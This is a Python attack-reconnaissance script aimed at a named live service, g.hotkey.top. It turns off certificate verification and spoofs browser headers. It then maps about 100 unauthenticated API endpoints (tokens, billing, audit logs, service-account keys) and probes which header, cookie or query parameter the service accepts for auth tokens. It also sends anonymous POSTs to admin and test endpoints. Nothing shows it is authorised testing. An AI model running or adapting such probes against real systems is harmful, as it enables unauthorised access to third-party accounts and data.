#!/usr/bin/env python3
# intent 246230: g.hotkey.top anonymous endpoint map (GET 87 paths) + token-channel oracle
import json, time, urllib.request, urllib.error, ssl
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
BASE = "https://g.hotkey.top"
EPS = ["/api/accounts", "/api/accounts/1", "/api/accounts/1/billing/restore", "/api/accounts/1/owner", "/api/accounts/1/pipeline", "/api/accounts/1/restore", "/api/accounts/1/select", "/api/accounts/1/terms/recheck", "/api/accounts/1/usage/sync", "/api/accounts/1/proxy", "/api/accounts/check", "/api/accounts/import-tokens", "/api/accounts/owner-options", "/api/accounts/pipeline/batch", "/api/announcement/latest", "/api/announcements", "/api/announcements/1", "/api/api-tokens", "/api/api-tokens/1", "/api/api-tokens/1/toggle", "/api/audit-logs", "/api/auth/google/exchange", "/api/auth/google/url", "/api/auth/logout", "/api/bgg-admin-settings", "/api/bgg-admin-settings/test", "/api/bgg/members", "/api/billing-accounts", "/api/dashboard", "/api/domains", "/api/domains/1", "/api/domains/import", "/api/gemini-test", "/api/login", "/api/logout", "/api/managers", "/api/managers/1", "/api/managers/1/upload-settings", "/api/managers/1/upload-settings/test", "/api/me", "/api/me/password", "/api/patrol-logs", "/api/patrol/cleanup-rejected", "/api/patrol/run", "/api/pending-uploads", "/api/pending-uploads/1/retry", "/api/pending-uploads/retry-all", "/api/principal/members", "/api/principal/members/1", "/api/principal/members/batch-alias", "/api/principals", "/api/principals/1/migrate", "/api/principals/1", "/api/principals/sync-bgg", "/api/projects", "/api/proxies", "/api/proxies/1", "/api/proxies/batch-delete", "/api/proxies/check", "/api/proxies/import", "/api/reports/member-usage", "/api/reports/member-usage/1/keys", "/api/reports/usage-snapshots/capture", "/api/service-account-key", "/api/session", "/api/settlements", "/api/turnstile-config", "/api/turnstile-settings", "/api/turnstile-settings/test", "/api/upload-key", "/api/upload-settings", "/api/upload-settings/test", "/api/usage/summary", "/api/usage/sync", "/api/users", "/api/users/1/settlements", "/api/users/1/bgg-member", "/api/users/1", "/api/users/batch-alias", "/api/users/batch-bgg-member", "/api/users/batch-manager", "/api/users/batch-principal", "/api/users/bgg-members/sync", "/api/webhook-settings", "/api/webhook-settings/logs", "/api/webhooks/bgg/settlement", "/api/docs", "/openapi.json", "/api/openapi.json", "/api/version", "/api/status", "/api/health", "/healthz", "/api/auth/google/config", "/api/auth/google/callback", "/api/v1", "/api/announcements/latest", "/api/announcement", "/listed", "/api/listed"]

def call(method, path, headers=None, body=None, timeout=20):
    h = {"User-Agent": UA, "Connection": "close", "Origin": BASE, "Referer": BASE + "/", "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(200000); code = r.status; hd = dict(r.headers)
    except urllib.error.HTTPError as e:
        code = e.code; b = e.read(200000); hd = dict(e.headers)
    except Exception as e:
        return 0, {}, "ERR " + str(e)[:150], round(time.time() - t, 2)
    return code, hd, b.decode("utf-8", "replace"), round(time.time() - t, 2)

print("=== A. anonymous GET map (87 bundle endpoints + extras) ===", flush=True)
for p in EPS:
    code, hd, b, dt = call("GET", p)
    print("%-45s %s %6dB | %s" % (p, code, len(b), b[:180].replace("\n", " ")), flush=True)
    time.sleep(0.25)

print("=== B. token-channel oracle on /api/me (fake vks_) ===", flush=True)
V = "vks_" + "a" * 32
tests = [
  ("none", {}, None),
  ("Bearer fake", {"Authorization": "Bearer " + V}, None),
  ("Bearer raw (no vks_)", {"Authorization": "Bearer " + "a" * 32}, None),
  ("Token fake", {"Authorization": "Token " + V}, None),
  ("bearer lc", {"Authorization": "bearer " + V}, None),
  ("Cookie token", {"Cookie": "token=" + V}, None),
  ("Cookie vks_token", {"Cookie": "vks_token=" + V}, None),
  ("Cookie access_token", {"Cookie": "access_token=" + V}, None),
  ("Cookie api_token", {"Cookie": "api_token=" + V}, None),
  ("Cookie session", {"Cookie": "session=" + V}, None),
  ("Cookie auth", {"Cookie": "auth=" + V}, None),
  ("Cookie vks_", {"Cookie": "vks_=" + V}, None),
  ("Cookie access_token+vks", {"Cookie": "access_token=" + V + "; token=" + V + "; vks_token=" + V + "; api_token=" + V + "; session=" + V + "; auth=" + V}, None),
  ("X-Auth-Token", {"X-Auth-Token": V}, None),
  ("X-Access-Token", {"X-Access-Token": V}, None),
  ("X-Token", {"X-Token": V}, None),
  ("X-Session-Token", {"X-Session-Token": V}, None),
  ("X-VKS-Token", {"X-VKS-Token": V}, None),
  ("X-Authorization", {"X-Authorization": "Bearer " + V}, None),
]
for lab, h, body in tests:
    code, hd, b, dt = call("GET", "/api/me", h, body)
    print("%-28s %s | %s" % (lab, code, b[:150].replace("\n", " ")), flush=True)
    time.sleep(0.25)
for q in ["?vks_token=" + V, "?api_token=" + V, "?access_token=" + V, "?token=" + V, "?auth=" + V, "?key=" + V]:
    code, hd, b, dt = call("GET", "/api/me" + q)
    print("%-28s %s | %s" % ("query " + q.split("=")[0], code, b[:150].replace("\n", " ")), flush=True)
    time.sleep(0.25)

print("=== C. method matrix on /api/me with Bearer fake ===", flush=True)
for m in ["POST", "HEAD", "OPTIONS", "PUT"]:
    code, hd, b, dt = call(m, "/api/me", {"Authorization": "Bearer " + V}, "" if m in ("POST", "PUT") else None)
    print("%-8s %s | %s | allow=%s" % (m, code, b[:150].replace("\n", " "), hd.get("Allow")), flush=True)
    time.sleep(0.25)

print("=== D. anon POST probe (empty json) ===", flush=True)
for p in ["/api/accounts/check", "/api/gemini-test", "/api/proxies/check", "/api/turnstile-settings/test", "/api/upload-settings/test", "/api/bgg-admin-settings/test", "/api/accounts/import-tokens", "/api/accounts/pipeline/batch", "/api/login", "/api/accounts/1/usage/sync", "/api/auth/google/exchange"]:
    code, hd, b, dt = call("POST", p, None, "{}")
    print("%-40s %s | %s" % (p, code, b[:150].replace("\n", " ")), flush=True)
    time.sleep(0.3)

print("=== E. announcement content ===", flush=True)
code, hd, b, dt = call("GET", "/api/announcement/latest")
print(code, b[:1000], flush=True)
code, hd, b, dt = call("GET", "/api/announcements")
print("announcements", code, b[:1000], flush=True)
print("DONE", flush=True)
